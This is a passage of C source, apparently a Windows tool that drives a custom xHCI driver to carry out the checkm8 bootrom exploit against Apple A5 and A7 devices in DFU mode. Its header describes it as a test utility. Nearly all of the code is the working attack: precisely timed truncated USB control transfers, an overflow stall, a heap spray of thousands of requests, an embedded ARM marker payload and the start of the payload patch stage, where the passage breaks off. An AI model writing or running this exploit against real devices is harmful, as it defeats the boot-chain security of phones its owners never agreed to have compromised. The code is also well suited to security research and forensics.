/* xHCI 测试工具：init / info / ports / rd / wr / reset */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <winioctl.h>
#include <sapi.h>
#include "payload_embed.h"
#include "payload_embed_a5.h"   /* A5 三个 CPID 的 payload / overwrite */
#include "payload_embed_a7.h"
#include "payload_embed_a7c.h"   /* A7 checkra1n payload（928 字节）*/   /* A7 (S5L8960) 64 位 notA9 + handler */

/* ---- 离线 TTS：读出提示语，说完才返回（无语音时静默跳过） ---- */
static void SpeakText(const wchar_t *text)
{
    ISpVoice *v = NULL;
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != (HRESULT)RPC_E_CHANGED_MODE) return;
    if (SUCCEEDED(CoCreateInstance(&CLSID_SpVoice, NULL, CLSCTX_ALL,
                                   &IID_ISpVoice, (void **)&v)) && v) {
        v->lpVtbl->Speak(v, text, SPF_DEFAULT, NULL);
        v->lpVtbl->Release(v);
    }
    if (SUCCEEDED(hr)) CoUninitialize();
}

#define IMAG_XHCI_INIT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x900, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x901, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CTRL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x902, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x903, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_LEAK   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x904, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_INFO   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x905, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_RDREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x906, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_WRREG  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x907, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_DUMP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x908, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_NOOP   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x909, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDTEST CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90A, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CFGEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_EVALCTX CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90C, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETBSR  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90D, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_REBUILD CTL_CODE(FILE_DEVICE_UNKNOWN, 0x917, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_PROBE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90E, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CAPS    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90F, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_STOPEP  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x910, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SETADDR CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ASYNC   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x912, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_CMDLOOP CTL_CODE(FILE_DEVICE_UNKNOWN, 0x913, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_SUBMIT  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x914, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_ABORT   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x915, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IMAG_XHCI_BULK    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x916, METHOD_BUFFERED, FILE_ANY_ACCESS)

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;      /* len = 写进 SETUP 的 wLength */
    unsigned long  timeout;
    unsigned long  outcc;
    unsigned long  outnt;
    unsigned long  dataLen;            /* 数据阶段实际长度；0 = 同 len（A5 溢出用） */
} CTRL_REQ;

typedef struct {
    unsigned long MaxSlots, MaxPorts, SlotId, Port, Connected;
    unsigned long CmdRingLo, EvtRingLo, DcbaLo, CrcrAtInit, CrcrNow, UsbStsNow, MaxScratch;
} INFO;

static HANDLE h;

/* 通用控制传输：返回 NTSTATUS 结果码，*pcc 带回 xHCI 完成码，数据拷到 out */
static unsigned short g_ctrl_to = 1500;   /* 控制传输超时 ms，可按抓包调整 */

static int do_ctrl(int rt, int req, int val, int idx, int len,
                   unsigned char *outbuf, unsigned long *pcc)
{
    static unsigned char buf[8192];
    CTRL_REQ q;
    DWORD got = 0;
    ZeroMemory(&q, sizeof(q));
    ZeroMemory(buf, sizeof(buf));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len; q.timeout = (unsigned short)g_ctrl_to;
    int r = ioctl(IMAG_XHCI_CTRL, &q, sizeof(q), buf, sizeof(buf), &got);
    CTRL_REQ *rr = (CTRL_REQ *)buf;
    if (pcc) *pcc = rr->outcc;
    if (outbuf) memcpy(outbuf, buf + sizeof(CTRL_REQ), len > 0 && len < 4096 ? len : 0);
    return r;
}


/* 读设备上下文里 EP0 的状态：0=Disabled 1=Running 2=Halted 3=Stopped */
static unsigned long ep0_state(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFF;
    unsigned long *ep = (unsigned long *)(b + 224 + 32);   /* DEV 块 + 插槽上下文 32B */
    return ep[0] & 7;
}


/* 命令环生产索引（用于判断是否卡在回绕点） */
static unsigned long cmd_idx(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFFFFFFFF;
    unsigned long *st8 = (unsigned long *)(b + 416);
    return st8[5];
}


/* 事件环消费索引 */
static unsigned long evt_idx(void)
{
    static unsigned char b[640];
    DWORD g = 0;
    if (ioctl(IMAG_XHCI_DUMP, NULL, 0, b, sizeof(b), &g)) return 0xFFFFFFFF;
    unsigned long *st8 = (unsigned long *)(b + 416);
    return st8[6];
}

/* ---------- checkm8 需要的原语 ---------- */

typedef struct {
    unsigned char  rt, req;
    unsigned short val, idx, len;
    unsigned short dataLen;      /* 0 = 与 len 相同；否则数据阶段单独长度 */
    unsigned long  delayUs;
    unsigned long  outcc, outsent, outnt, outrestart;
    unsigned long  outdata[4];
} ASYNC_REQ;

/* 微秒级忙等（Sleep 的精度只有 15.6ms，checkm8 的时序要求微秒级） */
static void udelay(unsigned long us)
{
    LARGE_INTEGER f, a, b;
    QueryPerformanceFrequency(&f);
    QueryPerformanceCounter(&a);
    do { QueryPerformanceCounter(&b); }
    while ((unsigned long)((b.QuadPart - a.QuadPart) * 1000000ULL / f.QuadPart) < us);
}

/* 提交后取消：返回 xHCI 完成码，*sent = 实际传输字节数 */
static unsigned long g_lastRst = 0;
static unsigned short g_asyncDataLen = 0;   /* 非 0 时覆盖 async 的数据阶段长度 */
static unsigned long  g_a5DelayUs = 250;
static unsigned long  g_a5LastData[4] = {0};  /* 最近一次 async 收到的前 16 字节 */     /* A5 每次传输后等多久再取消 */


/* fire-and-forget: submit SETUP(+DATA) only, no wait, no cancel */
static unsigned long submit_ctrl(int rt, int req, int val, int idx, int len,
                                 const unsigned char *data)
{
    static unsigned char inbuf[64 + 4096];
    ASYNC_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.delayUs = 0;
    memcpy(inbuf, &q, sizeof(q));
    if (len && data) memcpy(inbuf + sizeof(q), data, len);
    {
        DWORD g = 0;
        unsigned long out = 0;
        ioctl(IMAG_XHCI_SUBMIT, inbuf, sizeof(q) + (len ? len : 0), &out, sizeof(out), &g);
        return out;
    }
}

static unsigned long async_ctrl(int rt, int req, int val, int idx, int len,
                                const unsigned char *data, unsigned long delayUs,
                                unsigned long *sent)
{
    static unsigned char inbuf[64 + 4096];
    static unsigned char outbuf[64];
    ASYNC_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len;
    q.dataLen = g_asyncDataLen ? g_asyncDataLen : (unsigned short)len;
    q.delayUs = delayUs;
    memcpy(inbuf, &q, sizeof(q));
    {
        int dl = q.dataLen;
        if (dl && data) memcpy(inbuf + sizeof(q), data, dl);
        DWORD g = 0;
        ioctl(IMAG_XHCI_ASYNC, inbuf, sizeof(q) + (dl ? dl : 0), outbuf, sizeof(outbuf), &g);
    }
    ASYNC_REQ *rr = (ASYNC_REQ *)outbuf;
    if (sent) *sent = rr->outsent;
    memcpy(g_a5LastData, rr->outdata, sizeof(g_a5LastData));
    g_lastRst = rr->outrestart;
    return rr->outcc;
}

/* A5 专用传输原语：**不发状态阶段**。
   实测结论：A5 的 bootrom 在控制传输被中断之后，就不再完成后续传输的
   状态阶段；而 xHCI 的同步控制传输只有走到状态阶段才会产生完成事件，
   于是"任意一次 async 之后，所有 do_ctrl 都变成 cc=0xFFFF0000 无事件"。
   参考实现（checkm8-a5）本来也是全程 ctrlReq_SETUP + send_out，
   从来不主动发状态阶段，所以整条流程都必须走这条不带状态的路。 */
static unsigned long a5_xfer(int rt, int req, int val, int idx, int wlen,
                             const unsigned char *data, int dlen)
{
    static unsigned char tmp[4096];
    unsigned long cc = 0;

    g_ctrl_to = 300;
    if (dlen == 0) {
        do_ctrl(rt, req, val, idx, 0, NULL, &cc);
    } else if (rt & 0x80) {
        ZeroMemory(tmp, sizeof(tmp));
        do_ctrl(rt, req, val, idx, wlen, tmp, &cc);
        if (data && wlen > 0) memcpy((void *)data, tmp, wlen > 4096 ? 4096 : wlen);
    } else {
        do_ctrl_out_ex(rt, req, val, idx, wlen, data, dlen, 300, &cc);
    }
    g_ctrl_to = 1500;
    return cc;
}

/* 读序列号字符串（UTF-16LE → ASCII），用于判断是否已 PWND */
static int read_serial(char *out, int max)
{
    static unsigned char b[512];
    unsigned char dd[18];
    unsigned long cc;

    out[0] = 0;
    /* 先读设备描述符拿 iSerialNumber —— A4 是 3，A6 是 4，不能写死 */
    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    unsigned idx = dd[16];
    if (idx == 0) return 0;

    ZeroMemory(b, sizeof(b));
    do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x0409, 255, b, &cc);
    /* 传输失败、或者描述符长度不对，都换 0x040A 再试一次。
       A5（iPod touch 5）的 bootrom 只认 0x040A，给 0x0409 会返回无效数据，
       长度字段还偏偏大于 2，光看长度判断会漏掉。 */
    if ((cc != 1 && cc != 13) || b[0] <= 2 || (b[0] & 1)) {
        ZeroMemory(b, sizeof(b));
        do_ctrl(0x80, 6, (0x03 << 8) | idx, 0x040A, 255, b, &cc);
    }
    int n = b[0];
    if (n <= 2) return 0;
    int k = 0;
    for (int i = 2; i < n && k < max - 1; i += 2) {
        unsigned short ch = b[i] | (b[i + 1] << 8);
        out[k++] = (ch < 128) ? (char)ch : '?';
    }
    out[k] = 0;
    return k;
}

/* 探针 payload（0x40 字节，位置无关）：
       push {r4,lr}
       ldr  r0,=0x3402DE00      ; 串号字符串缓冲
   loop: ldrb r1,[r0]; cmp r1,#0; beq found; adds r0,#1; b loop
   found: ldr r1,=" PWND"; str r1,[r0]; movs r0,#0; pop {r4,pc}
   只写标记、不改任何表项，跑完安全返回 —— 用来判定 overwrite 到底有没有写中。 */
static const unsigned char g_a5_marker[0x40] = {
    0xB5,0x10, 0x46,0xC0, 0x48,0x04, 0x78,0x01,
    0x29,0x00, 0xD0,0x02, 0x30,0x01, 0xE7,0xFA,
    0x49,0x02, 0x60,0x01, 0x20,0x00, 0xBD,0x10,
    0x00,0xDE,0x02,0x34,   /* 0x3402DE00 */
    0x20,0x50,0x57,0x4E,   /* " PWND" */
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00
};

/* DFU GET_STATUS：bState 在第 5 字节。
   2 = dfuIDLE（正常待命）  6 = dfuMANIFEST-SYNC（在等复位）  7 = dfuMANIFEST  10 = dfuERROR
   设备对 6 字节的请求会回一个满 64 字节包（babble），所以直接按 0x40 请求。 */
static unsigned long a5_status(const char *tag)
{
    static unsigned char st[0x40];
    unsigned long cc = 0;
    ZeroMemory(st, sizeof(st));
    do_ctrl(0xA1, 3, 0, 0, 0x40, st, &cc);
    printf("  [status %s] cc=%lu state=%u\n", tag, cc, st[4]);
    return (cc == 1 || cc == 13) ? st[4] : 0xFF;
}

/* 复位之后必须等设备自己从 MANIFEST 退回 dfuIDLE：
   只有真正退出 DFU 那一下，bootrom 才会 free 掉 io_buffer，
   全局数据阶段指针才会变成悬空 —— UAF 就是这么来的。
   参考实现这一步是由 USB 库的重枚举状态机隐式拖了几百毫秒。 */
/* 读 idProduct：1227 = DFU，1281 = Recovery（iBoot）。
   用来确认阶段之间那次复位之后设备到底是回 DFU 还是跑飞进了恢复模式。 */
static int a5_pid(void)
{
    static unsigned char b[0x40];
    unsigned long cc = 0;
    ZeroMemory(b, sizeof(b));
    do_ctrl(0x80, 6, 0x0100, 0, 0x40, b, &cc);
    if (b[1] != 1) return -1;
    return b[10] | (b[11] << 8);
}

/* 端口复位 = 总线复位（SE0），并打印驱动返回的四个诊断值：
   stage 走到 3 才算完成复位+寻址；portsc 用来确认端口真的重新训练过。 */
static int a5_reset(int port)
{
    ULONG die[2];
    DWORD g = 0;
    unsigned long diag[4] = {0, 0, 0, 0};
    die[0] = (ULONG)port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), diag, sizeof(diag), &g);
    printf("  [reset] stage=%lu portsc=%08lX slot=%lu nt=%08lX\n",
           diag[0], diag[1], diag[2], diag[3]);
    return (int)diag[0];
}

static int a5_wait_idle(const char *tag, int timeoutMs)
{
    int waited = 0, i = 0;
    unsigned long state = 0xFF;
    while (waited < timeoutMs) {
        state = a5_status(tag);
        if (state == 2) return 0;
        Sleep(50);
        waited += 50;
        if (++i > 40) break;
    }
    printf("  >> 等 dfuIDLE 超时（最后 state=%lu）\n", state);
    return -1;
}

/* A5 专用串号探测：固定读字符串描述符索引 4、语言 0x040A。
   不走 read_serial —— 它先读 18 字节设备描述符，这条路径上会"假成功"
   （cc=1 但缓冲全 0），iSerialNumber 拿到 0 就再也读不到。
   刚端口复位完设备要几十毫秒才应答，所以要重试。 */
static int a5_probe_serial(char *out, int max)
{
    static unsigned char b[256];
    unsigned long cc = 0;
    int attempt, i, n, k;

    out[0] = 0;
    for (attempt = 0; attempt < 6; attempt++) {
        ZeroMemory(b, sizeof(b));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, b, &cc);
        if (b[0] > 2 && b[1] == 0x03) {
            n = b[0]; k = 0;
            for (i = 2; i < n && i < 0x3E && k < max - 1; i += 2) {
                unsigned short ch = (unsigned short)(b[i] | (b[i + 1] << 8));
                out[k++] = (ch < 128) ? (char)ch : '.';
            }
            out[k] = 0;
            return k;
        }
        Sleep(100);
    }
    return 0;
}


static int do_ctrl_out(int rt, int req, int val, int idx, int len, const unsigned char *data,
                       unsigned long *pcc)
{
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)len; q.timeout = 1500;
    memcpy(inbuf, &q, sizeof(q));
    if (len && data) memcpy(inbuf + sizeof(q), data, len);
    DWORD g = 0;
    int r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + len, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    return r;
}

/* 轮询 DFU 状态直到离开 dfuDNBUSY(4)，返回 bState，-1=超时 */
static int dfu_wait_idle(int tries)
{
    unsigned char s[6];
    unsigned long cc;
    for (int i = 0; i < tries; i++) {
        ZeroMemory(s, sizeof(s));
        do_ctrl(0xA1, 3, 0, 0, 6, s, &cc);
        if (s[4] != 4) return s[4];
        Sleep(10);
    }
    return -1;
}

static void dumphex(const unsigned char *d, int n)
{
    for (int i = 0; i < n && i < 32; i++) printf("%02X ", d[i]);
    printf("\n");
}

static int ioctl(DWORD code, void *in, DWORD inLen, void *out, DWORD outLen, DWORD *got)
{
    DWORD g = 0;
    BOOL ok = DeviceIoControl(h, code, in, inLen, out, outLen, &g, NULL);
    if (got) *got = g;
    return ok ? 0 : (int)GetLastError();
}

static unsigned long rdreg(unsigned long off)
{
    unsigned long v = 0;
    ioctl(IMAG_XHCI_RDREG, &off, sizeof(off), &v, sizeof(v), NULL);
    return v;
}

/* 数据阶段长度可以超过 SETUP 里声明的 wLength。
   A5 的 checkm8 就靠这个：设备按 wLength 分配接收缓冲，
   总线上却多送一截，溢出的字节落进相邻的堆块。 */
static int do_ctrl_out_ex(int rt, int req, int val, int idx, int wlen,
                          const unsigned char *data, int dlen, int timeout,
                          unsigned long *pcc)
{
    static unsigned char inbuf[8192];
    static unsigned char outbuf[128];
    CTRL_REQ q;
    DWORD g = 0;
    int r;

    ZeroMemory(&q, sizeof(q));
    q.rt = (unsigned char)rt; q.req = (unsigned char)req;
    q.val = (unsigned short)val; q.idx = (unsigned short)idx;
    q.len = (unsigned short)wlen;
    q.dataLen = (unsigned long)dlen;
    q.timeout = (unsigned short)timeout;
    memcpy(inbuf, &q, sizeof(q));
    if (dlen && data) memcpy(inbuf + sizeof(q), data, dlen);
    r = ioctl(IMAG_XHCI_CTRL, inbuf, sizeof(q) + dlen, outbuf, sizeof(outbuf), &g);
    if (pcc) *pcc = ((CTRL_REQ *)outbuf)->outcc;
    return r;
}


/* ---- gaster 阶段（供 pwnG 复用，顺序可换） ---- */
static int g_reset(unsigned long *pcc) {
    static unsigned char z[0x40];
    unsigned char st[6];
    int k;
    unsigned long cc = 0;
    memset(z, 0, sizeof(z));
    do_ctrl_out(0x21, 1, 0, 0, 16, z, &cc);
    printf("   dnload16 cc=%lu\n", cc);
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("   dnload0  cc=%lu\n", cc);
    for (k = 0; k < 8; k++) {
        memset(st, 0, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("   status state=%u cc=%lu\n", st[4], cc);
        if (st[4] == 8) break;
        Sleep(20);
    }
    do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
    printf("   dnload64 cc=%lu\n", cc);
    if (pcc) *pcc = cc;
    return 0;
}

static int g_setup(void) {
    unsigned long cc = 0;
    int k;
    static unsigned char z[0x40];
    static unsigned char fill[0x800];      /* 只做垫片，不能用 payload 的内容 */
    memset(z, 0, sizeof(z));
    memset(fill, 'A', sizeof(fill));
    for (k = 0; k < 20; k++) {
        unsigned long sent = 0;
        async_ctrl(0x21, 1, 0, 0, 0x800, fill, 4000, &sent);
        printf("   async sent=0x%lX\n", sent);
        if (sent < 0x640) {
            do_ctrl_out(0x00, 0, 0, 0, (int)(0x640 - sent), fill, &cc);
            printf("   push %lu cc=%lu\n", 0x640 - sent, cc);
            if (cc == 6) return 0;
        }
        do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
        Sleep(5);
    }
    printf("   SETUP failed\n");
    return 1;
}

static int g_spray(int n, int doclr) {
    unsigned long cc = 0;
    int i, bad = 0, gone = 0;
    for (i = 0; i < n; i++) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        if (cc != 6) bad++;
        if ((i % 50) == 49) {
            unsigned long die[2] = { 1, 0x103 };
            DWORD g = 0;
            char ser[256];
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            ZeroMemory(ser, sizeof(ser));
            read_serial(ser, sizeof(ser));
            if (!strstr(ser, "CPID:")) { gone = 1; printf("   i=%d 设备失联\n", i); break; }
            printf("   i=%d non-stall=%d\n", i + 1, bad);
        }
    }
    if (doclr) {
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("   clr_status cc=%lu\n", cc);
    }
    printf("   spray done, non-stall=%d gone=%d\n", bad, gone);
    return gone;
}

/* ================== A7（S5L8960）：iPhone 5s / iPad Air ==================
   严格照 0x7ff/gaster 的 checkm8_stage_{reset,setup,spray,patch} 写：
       RESET -> SETUP -> SPRAY(7936) -> PATCH
   和 A6 的差别：
     · payload 是 64 位 notA9（不是 armv7）
     · overwrite 只有 0x30 字节，callback 在 +0x20，值 0x180380000
     · spray 是 7936 次 0x02/0x03 wIndex=0x80（每次都必须 STALL）
   gaster 采用 Apache-2.0，payload 二进制原样嵌入、未修改。 */

static void a7_put64(unsigned char *p, unsigned long long v) { memcpy(p, &v, 8); }

static int a7_dfu_state(void)
{
    unsigned char b[8];
    unsigned long cc = 0;
    ZeroMemory(b, sizeof(b));
    do_ctrl(0xA1, 3, 0, 0, 6, b, &cc);
    return (cc == 1) ? (int)b[4] : -1;
}

/* 零长度 DNLOAD + 连读三次状态，期望 MANIFEST_SYNC(6) → MANIFEST(7) → WAIT_RESET(8) */
static int a7_wait_reset(void)
{
    unsigned long cc = 0;
    int s1, s2, s3;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    s1 = a7_dfu_state();
    s2 = a7_dfu_state();
    s3 = a7_dfu_state();
    return (s1 == 6 && s2 == 7 && s3 == 8);
}

static int a7_pwn(unsigned long port, int leakOverride, int sprayDelayUs)
{
    unsigned long die[2], cc = 0, sent = 0;
    char ser[256];
    static unsigned char zeros[0x800];
    static unsigned char data[0x800];
    unsigned char ow[0x30];
    int i, ok, guard, tries;
    int LEAK = (leakOverride > 0) ? leakOverride : 7936;
    if (sprayDelayUs <= 0) sprayDelayUs = 300;   /* 给设备侧留处理时间 */
    const unsigned long PAD = 0x5C0;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(data, sizeof(data));

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(200);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7，停手\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经是 pwned DFU\n"); return 0; }

    /* ---------------- 1. RESET ---------------- */
    printf("[1/4] reset\n");
    /* 只有当设备停在 ERROR 时才清状态：在 dfuIDLE 下发 CLR_STATUS 是非法的，
       反而会把设备推进错误状态（上一轮就是这么把好好的设备搞卡的）。 */
    {
        int st0 = a7_dfu_state();
        printf("  开工状态=%d\n", st0);
        /* 上一轮跑到一半会停在 5（DNLOAD-IDLE）：先把这次下载收尾（零长度 DNLOAD
           推到 WAIT_RESET），再端口复位，就能回到干净的 2，不用断电。 */
        if (st0 == 5) {
            int k;
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            Sleep(250);
            for (k = 0; k < 4; k++) { st0 = a7_dfu_state(); if (st0 == 8) break; Sleep(120); }
            printf("  收尾到状态=%d，端口复位\n", st0);
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            st0 = a7_dfu_state();
            printf("  复位后状态=%d\n", st0);
        }
        if (st0 != 2 && st0 != -1) {
            do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);     /* DFU_CLR_STATUS */
            Sleep(120);
            printf("  清错误 cc=%lu 之后状态=%d\n", cc, a7_dfu_state());
        }
    }
    ok = 0;
    for (tries = 0; tries < 3 && !ok; tries++) {
        do_ctrl_out(0x21, 1, 0, 0, 16, zeros, &cc);
        printf("  dnload16 cc=%lu\n", cc);
        if (a7_wait_reset()) { ok = 1; break; }
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);   /* DFU_CLR_STATUS */
        Sleep(300);
    }
    if (!ok) { printf("  reset 阶段失败\n"); return 2; }
    do_ctrl_out(0x21, 1, 0, 0, 64, zeros, &cc);
    printf("  dnload64 cc=%lu\n", cc);

    /* ---------------- 2. SETUP ----------------
       发 0x800 的截断传输，再用 00/00 补上剩下的 PAD-sent 字节，
       这次补发必须被 STALL —— 这就是溢出点。 */
    printf("[2/4] setup\n");
    ok = 0;
    {
        /* 关键：这次 0x800 的传输必须"传一半就被掐断"（sent < 0x5C0），
           然后用 00/00 补剩下的字节，补发才可能 STALL —— 那就是溢出点。
           所以超时要自适应：全传完了说明掐晚了→缩短；一点没传→加长。 */
        unsigned long tmo = 400;
        for (i = 0; i < 80 && !ok; i++) {
            unsigned long c2 = 0;
            g_asyncDataLen = 0x800;
            cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, tmo, &sent);
            g_asyncDataLen = 0;
            if ((cc == 1 || cc == 13 || cc == 26 || cc == 27) && sent < PAD) {
                do_ctrl_out(0x00, 0x00, 0, 0, (int)(PAD - sent), zeros, &c2);
                if (c2 == 6) { ok = 1; break; }
                tmo += 100;
            } else {
                do_ctrl_out(0x21, 1, 0, 0, 64, zeros, &c2);
                if (sent == 0)      tmo += 200;
                else if (sent >= PAD) { if (tmo > 150) tmo -= 100; }
                else                tmo += 100;
            }
        }
    }
    printf("  setup %s  sent=0x%lX\n", ok ? "OK" : "失败", sent);
    if (!ok) return 3;

    /* ---------------- 3. SPRAY ---------------- */
    printf("[3/4] spray %d\n", LEAK);
    for (i = 0; i < LEAK; i++) {
        guard = 0;
        do {
            cc = 0;
            do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        } while (cc != 6 && ++guard < 8);
        if (cc != 6) { printf("  第 %d 次没 STALL（cc=%lu），停\n", i, cc); return 4; }
        /* 密集探针：找出"第几次之后 DFU 状态机不再回应"的临界点 */
        if (getenv("A7_PROBE")) {
            static const int at[] = {1, 2, 5, 10, 20, 50, 100, 200, 400, 800, 1600, 3200};
            int k, hit = 0;
            for (k = 0; k < (int)(sizeof(at) / sizeof(at[0])); k++)
                if (i + 1 == at[k]) hit = 1;
            if (hit) {
                unsigned char pb[8];
                unsigned long pc2 = 0;
                if (getenv("A7_NOOP_PROBE")) {
                    unsigned long d2[2] = {0, 0};
                    ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
                    printf("  (第 %d 次后先 NOOP 重建环 cc=%lu)\n", i + 1, d2[0]);
                }
                ZeroMemory(pb, sizeof(pb));
                do_ctrl(0xA1, 3, 0, 0, 6, pb, &pc2);
                printf("  第 %d 次后 GET_STATUS cc=%lu\n", i + 1, pc2);
            }
        }
        /* macOS 的 USB 栈在每次 STALL 之后会自动清 halt，我们只做了主机侧 Reset EP。
           补一条 ClearFeature，验证"设备侧 halt 没清"这个假设。 */
        if (getenv("A7_CLRFEAT")) {
            unsigned long c1 = 0;
            do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &c1);
        }
        /* 不再插探针：喷的过程中任何额外请求都会把设备推向饱和 */
        udelay(sprayDelayUs);
        if ((i % 1000) == 999) printf("  %d\n", i + 1);
    }
    /* 照 gaster：喷完不插任何请求，直接进 patch。
       它那句 CLR_STATUS 是"发了不看结果"，而我们的驱动在超时后会去恢复端点，
       反而把 EP0 弄坏 —— 所以这里干脆不发。 */

    /* 但我们的实测是：喷完之后 EP0 被 HALT，什么都发不进去。
       端口复位能救活 EP0，而且不丢 DFU 状态和 SRAM —— 那就先复位再做 overwrite。 */
    if (getenv("A7_RESET_AFTER_SPRAY")) {
        printf("  喷后端口复位救 EP0 ...\n");
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
        printf("  复位后状态=%d\n", a7_dfu_state());
    }

    /* ---------------- 4. PATCH ---------------- */
    printf("[4/4] patch\n");
    {
        int body    = g_a7_notA9_sz;                  /* 104 */
        int hsz     = g_a7_handler_struct_sz;         /* 56 */
        int psz     = (int)sizeof(g_a7_payload_notA9) - body;   /* 112 */
        int hbodysz = (int)sizeof(g_a7_handler) - hsz;         /* 192 */
        unsigned char *p;
        int off = 0;

        /* 布局与 gaster 一致：payload 体 → notA9 结构 → handler 体 → handle 结构 */
        memcpy(data + off, g_a7_payload_notA9, psz); off += psz;

        p = data + off;
        memcpy(p, " PWND:[checkm8]", 15);
